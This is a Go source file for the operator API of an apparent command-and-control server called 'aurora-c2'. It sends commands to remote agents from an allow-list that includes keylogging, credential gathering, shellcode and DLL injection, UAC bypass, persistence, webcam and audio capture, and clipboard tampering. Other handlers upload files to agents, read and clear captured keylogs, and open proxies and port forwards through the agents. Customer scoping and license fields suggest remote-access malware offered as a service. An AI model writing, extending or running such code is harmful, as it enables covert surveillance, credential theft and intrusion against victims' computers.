package api

import (
	"encoding/json"
	"errors"
	"io"
	"net/http"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"time"

	"aurora-c2/pkg/protocol"
	"aurora-c2/server/internal/hub"
	"aurora-c2/server/internal/store"
)

// allowedCommands is the set of agent commands an operator may invoke
// through the generic command/RPC endpoints. Internal streaming commands are
// excluded.
var allowedCommands = map[string]bool{
	protocol.CmdShellExec:       true,
	protocol.CmdFileList:        true,
	protocol.CmdFileDownload:    true,
	protocol.CmdProcessList:     true,
	protocol.CmdProcessKill:     true,
	protocol.CmdScreenCapture:   true,
	protocol.CmdKeylogStart:     true,
	protocol.CmdKeylogStop:      true,
	protocol.CmdClipboardGet:    true,
	protocol.CmdClipboardSet:    true,
	protocol.CmdPersistInstall:  true,
	protocol.CmdPersistRemove:   true,
	protocol.CmdCredGather:      true,
	protocol.CmdInjectShellcode: true,
	protocol.CmdInjectDLL:       true,
	protocol.CmdUACBypass:       true,
	protocol.CmdAudioRecord:     true,
	protocol.CmdWebcamCapture:   true,
	protocol.CmdEnvCheck:        true,
	protocol.CmdAgentExit:       true,
	protocol.CmdAgentUninstall:  true,
	protocol.CmdAgentUpdate:     true,
}

func (s *Server) handleListAgents(w http.ResponseWriter, r *http.Request, u *store.User) {
	q := r.URL.Query()
	status := q.Get("status")
	if status != "" && status != "online" && status != "offline" {
		writeError(w, http.StatusBadRequest, "status must be online or offline")
		return
	}
	limit := atoiDefault(q.Get("limit"), 100)
	offset := atoiDefault(q.Get("offset"), 0)
	filter := store.AgentFilter{
		CustomerScope: "",
		Status:        status,
		Search:        strings.TrimSpace(q.Get("search")),
		LicenseID:     q.Get("licenseId"),
		Limit:         limit,
		Offset:        offset,
	}
	if !isGlobal(u) {
		filter.CustomerScope = u.CustomerID
	}
	items, total, err := s.store.ListAgents(r.Context(), filter)
	if err != nil {
		writeError(w, http.StatusInternalServerError, "could not list agents")
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{"items": items, "total": total})
}

func (s *Server) handleGetAgent(w http.ResponseWriter, r *http.Request, u *store.User) {
	agent, err := s.agentForUser(r, u, r.PathValue("id"))
	if err != nil {
		writeStoreError(w, err, "could not load agent")
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{"agent": agent})
}

func (s *Server) handleDeleteAgent(w http.ResponseWriter, r *http.Request, u *store.User) {
	agent, err := s.agentForUser(r, u, r.PathValue("id"))
	if err != nil {
		writeStoreError(w, err, "could not load agent")
		return
	}
	s.hub.KickAgent(agent.ID, "deleted by operator")
	if err := s.store.DeleteAgent(r.Context(), agent.ID); err != nil {
		writeStoreError(w, err, "could not delete agent")
		return
	}
	if filepath.Base(agent.ID) == agent.ID {
		_ = os.RemoveAll(filepath.Join(s.hub.DataDir(), "artifacts", agent.ID))
	}
	s.audit(r, u, "agent.delete", agent.ID, map[string]any{"hostname": agent.Hostname})
	writeJSON(w, http.StatusOK, map[string]bool{"ok": true})
}

type commandRequest struct {
	Type  string          `json:"type"`
	Args  json.RawMessage `json:"args"`
	Queue bool            `json:"queue"`
}

func (s *Server) handleAgentCommand(w http.ResponseWriter, r *http.Request, u *store.User) {
	agent, err := s.agentForUser(r, u, r.PathValue("id"))
	if err != nil {
		writeStoreError(w, err, "could not load agent")
		return
	}
	var req commandRequest
	if err := decodeJSON(r, &req); err != nil {
		writeError(w, http.StatusBadRequest, "invalid request")
		return
	}
	if !allowedCommands[req.Type] {
		writeError(w, http.StatusBadRequest, "unsupported command type")
		return
	}
	args := req.Args
	if len(args) == 0 {
		args = json.RawMessage("{}")
	}
	if !json.Valid(args) {
		writeError(w, http.StatusBadRequest, "args must be valid JSON")
		return
	}
	cmd, err := s.hub.IssueCommand(r.Context(), agent, u, req.Type, args, req.Queue)
	if err != nil {
		if errors.Is(err, hub.ErrAgentOffline) {
			writeError(w, http.StatusConflict, "agent is offline")
			return
		}
		writeError(w, http.StatusInternalServerError, "could not issue command")
		return
	}
	s.audit(r, u, "agent.command", agent.ID, map[string]any{"type": req.Type, "commandId": cmd.ID})
	writeJSON(w, http.StatusOK, map[string]any{"command": cmd})
}

type rpcRequest struct {
	Type      string          `json:"type"`
	Args      json.RawMessage `json:"args"`
	TimeoutMs int             `json:"timeoutMs"`
}

type rpcResponse struct {
	CommandID string          `json:"commandId"`
	OK        bool            `json:"ok"`
	Output    string          `json:"output,omitempty"`
	Error     string          `json:"error,omitempty"`
	Data      json.RawMessage `json:"data,omitempty"`
}

func (s *Server) handleAgentRPC(w http.ResponseWriter, r *http.Request, u *store.User) {
	agent, err := s.agentForUser(r, u, r.PathValue("id"))
	if err != nil {
		writeStoreError(w, err, "could not load agent")
		return
	}
	var req rpcRequest
	if err := decodeJSON(r, &req); err != nil {
		writeError(w, http.StatusBadRequest, "invalid request")
		return
	}
	if !allowedCommands[req.Type] {
		writeError(w, http.StatusBadRequest, "unsupported command type")
		return
	}
	args := req.Args
	if len(args) == 0 {
		args = json.RawMessage("{}")
	}
	if !json.Valid(args) {
		writeError(w, http.StatusBadRequest, "args must be valid JSON")
		return
	}
	timeout := 30 * time.Second
	if req.TimeoutMs > 0 {
		timeout = time.Duration(req.TimeoutMs) * time.Millisecond
	}
	if timeout > 180*time.Second {
		timeout = 180 * time.Second
	}
	res, cmd, err := s.hub.RPC(r.Context(), agent, u, req.Type, args, timeout)
	if err != nil {
		switch {
		case errors.Is(err, hub.ErrAgentOffline):
			writeError(w, http.StatusConflict, "agent is offline")
		case errors.Is(err, hub.ErrTimeout):
			payload := map[string]any{"error": "command timed out"}
			if cmd != nil {
				payload["commandId"] = cmd.ID
			}
			writeJSON(w, http.StatusGatewayTimeout, payload)
		default:
			writeError(w, http.StatusInternalServerError, "command failed")
		}
		return
	}
	resp := rpcResponse{CommandID: cmd.ID, OK: res.Status == "ok", Output: res.Output, Error: res.Error, Data: res.Data}
	s.audit(r, u, "agent.command", agent.ID, map[string]any{"type": req.Type, "commandId": cmd.ID, "ok": resp.OK})
	writeJSON(w, http.StatusOK, resp)
}

func (s *Server) handleListCommands(w http.ResponseWriter, r *http.Request, u *store.User) {
	agent, err := s.agentForUser(r, u, r.PathValue("id"))
	if err != nil {
		writeStoreError(w, err, "could not load agent")
		return
	}
	limit := atoiDefault(r.URL.Query().Get("limit"), 100)
	items, err := s.store.ListCommands(r.Context(), agent.ID, limit)
	if err != nil {
		writeError(w, http.StatusInternalServerError, "could not list commands")
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{"items": items})
}

func (s *Server) handleListEvents(w http.ResponseWriter, r *http.Request, u *store.User) {
	agent, err := s.agentForUser(r, u, r.PathValue("id"))
	if err != nil {
		writeStoreError(w, err, "could not load agent")
		return
	}
	limit := atoiDefault(r.URL.Query().Get("limit"), 100)
	items, err := s.store.ListEvents(r.Context(), agent.ID, r.URL.Query().Get("kind"), limit)
	if err != nil {
		writeError(w, http.StatusInternalServerError, "could not list events")
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{"items": items})
}

func (s *Server) handleAgentArtifacts(w http.ResponseWriter, r *http.Request, u *store.User) {
	agent, err := s.agentForUser(r, u, r.PathValue("id"))
	if err != nil {
		writeStoreError(w, err, "could not load agent")
		return
	}
	limit := atoiDefault(r.URL.Query().Get("limit"), 100)
	items, err := s.store.ListArtifacts(r.Context(), agent.ID, agent.CustomerID, limit)
	if err != nil {
		writeError(w, http.StatusInternalServerError, "could not list artifacts")
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{"items": items})
}

func (s *Server) handleListKeylogs(w http.ResponseWriter, r *http.Request, u *store.User) {
	agent, err := s.agentForUser(r, u, r.PathValue("id"))
	if err != nil {
		writeStoreError(w, err, "could not load agent")
		return
	}
	limit := atoiDefault(r.URL.Query().Get("limit"), 500)
	items, err := s.store.ListKeylogs(r.Context(), agent.ID, limit)
	if err != nil {
		writeError(w, http.StatusInternalServerError, "could not list keylogs")
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{"items": items})
}

func (s *Server) handleClearKeylogs(w http.ResponseWriter, r *http.Request, u *store.User) {
	agent, err := s.agentForUser(r, u, r.PathValue("id"))
	if err != nil {
		writeStoreError(w, err, "could not load agent")
		return
	}
	if err := s.store.ClearKeylogs(r.Context(), agent.ID); err != nil {
		writeError(w, http.StatusInternalServerError, "could not clear keylogs")
		return
	}
	s.audit(r, u, "agent.keylogs.clear", agent.ID, nil)
	writeJSON(w, http.StatusOK, map[string]bool{"ok": true})
}

func (s *Server) handleAgentUpload(w http.ResponseWriter, r *http.Request, u *store.User) {
	agent, err := s.agentForUser(r, u, r.PathValue("id"))
	if err != nil {
		writeStoreError(w, err, "could not load agent")
		return
	}
	if !s.hub.IsOnline(agent.ID) {
		writeError(w, http.StatusConflict, "agent is offline")
		return
	}
	const maxUpload = 64 << 20
	r.Body = http.MaxBytesReader(w, r.Body, maxUpload+(4<<20))
	if err := r.ParseMultipartForm(16 << 20); err != nil {
		writeError(w, http.StatusBadRequest, "invalid multipart upload or file too large")
		return
	}
	destPath := strings.TrimSpace(r.FormValue("path"))
	if destPath == "" {
		writeError(w, http.StatusBadRequest, "destination path is required")
		return
	}
	file, _, err := r.FormFile("file")
	if err != nil {
		writeError(w, http.StatusBadRequest, "file is required")
		return
	}
	defer file.Close()
	data, err := io.ReadAll(io.LimitReader(file, maxUpload+1))
	if err != nil {
		writeError(w, http.StatusBadRequest, "could not read upload")
		return
	}
	if len(data) > maxUpload {
		writeError(w, http.StatusRequestEntityTooLarge, "file exceeds 64 MiB upload limit")
		return
	}
	res, cmd, err := s.hub.UploadFile(r.Context(), agent, u, destPath, data, 180*time.Second)
	if err != nil {
		if errors.Is(err, hub.ErrTimeout) {
			writeError(w, http.StatusGatewayTimeout, "upload timed out")
			return
		}
		writeError(w, http.StatusInternalServerError, "upload failed")
		return
	}
	resp := rpcResponse{CommandID: cmd.ID, OK: res.Status == "ok", Output: res.Output, Error: res.Error, Data: res.Data}
	s.audit(r, u, "agent.upload", agent.ID, map[string]any{"path": destPath, "size": len(data), "ok": resp.OK})
	writeJSON(w, http.StatusOK, resp)
}

func (s *Server) handleProxyStart(w http.ResponseWriter, r *http.Request, u *store.User) {
	agent, err := s.agentForUser(r, u, r.PathValue("id"))
	if err != nil {
		writeStoreError(w, err, "could not load agent")
		return
	}
	info, err := s.hub.StartProxy(agent.ID, agent.CustomerID)
	if err != nil {
		if errors.Is(err, hub.ErrAgentOffline) {
			writeError(w, http.StatusConflict, "agent is offline")
			return
		}
		writeError(w, http.StatusInternalServerError, "could not start proxy")
		return
	}
	s.audit(r, u, "agent.proxy.start", agent.ID, map[string]any{"port": info.Port})
	writeJSON(w, http.StatusOK, map[string]any{"proxy": info})
}

type forwardRequest struct {
	RemoteHost string `json:"remoteHost"`
	RemotePort int    `json:"remotePort"`
	LocalPort  int    `json:"localPort"`
}

func (s *Server) handleForwardStart(w http.ResponseWriter, r *http.Request, u *store.User) {
	agent, err := s.agentForUser(r, u, r.PathValue("id"))
	if err != nil {
		writeStoreError(w, err, "could not load agent")
		return
	}
	var req forwardRequest
	if err := decodeJSON(r, &req); err != nil {
		writeError(w, http.StatusBadRequest, "invalid request")
		return
	}
	req.RemoteHost = strings.TrimSpace(req.RemoteHost)
	if req.RemoteHost == "" || req.RemotePort < 1 || req.RemotePort > 65535 {
		writeError(w, http.StatusBadRequest, "remoteHost and a remotePort between 1 and 65535 are required")
		return
	}
	if req.LocalPort < 0 || req.LocalPort > 65535 {
		writeError(w, http.StatusBadRequest, "localPort must be between 0 and 65535")
		return
	}
	info, err := s.hub.StartForward(agent.ID, agent.CustomerID, req.RemoteHost, req.RemotePort, req.LocalPort)
	if err != nil {
		if errors.Is(err, hub.ErrAgentOffline) {
			writeError(w, http.StatusConflict, "agent is offline")
			return
		}
		writeError(w, http.StatusConflict, err.Error())
		return
	}
	s.audit(r, u, "agent.forward.start", agent.ID, map[string]any{
		"remoteHost": info.RemoteHost, "remotePort": info.RemotePort, "localPort": info.Port,
	})
	writeJSON(w, http.StatusOK, map[string]any{"proxy": info})
}

func (s *Server) handleProxyStop(w http.ResponseWriter, r *http.Request, u *store.User) {
	agent, err := s.agentForUser(r, u, r.PathValue("id"))
	if err != nil {
		writeStoreError(w, err, "could not load agent")
		return
	}
	s.hub.StopProxy(agent.ID)
	s.audit(r, u, "agent.listener.stop", agent.ID, nil)
	writeJSON(w, http.StatusOK, map[string]bool{"ok": true})
}

func (s *Server) handleProxyStatus(w http.ResponseWriter, r *http.Request, u *store.User) {
	agent, err := s.agentForUser(r, u, r.PathValue("id"))
	if err != nil {
		writeStoreError(w, err, "could not load agent")
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{"proxy": s.hub.ProxyStatus(agent.ID)})
}

func (s *Server) handleAgentDisconnect(w http.ResponseWriter, r *http.Request, u *store.User) {
	agent, err := s.agentForUser(r, u, r.PathValue("id"))
	if err != nil {
		writeStoreError(w, err, "could not load agent")
		return
	}
	s.hub.KickAgent(agent.ID, "disconnected by operator")
	s.audit(r, u, "agent.disconnect", agent.ID, nil)
	writeJSON(w, http.StatusOK, map[string]bool{"ok": true})
}

func atoiDefault(s string, def int) int {
	if s == "" {
		return def
	}
	n, err := strconv.Atoi(s)
	if err != nil {
		return def
	}
	return n
}
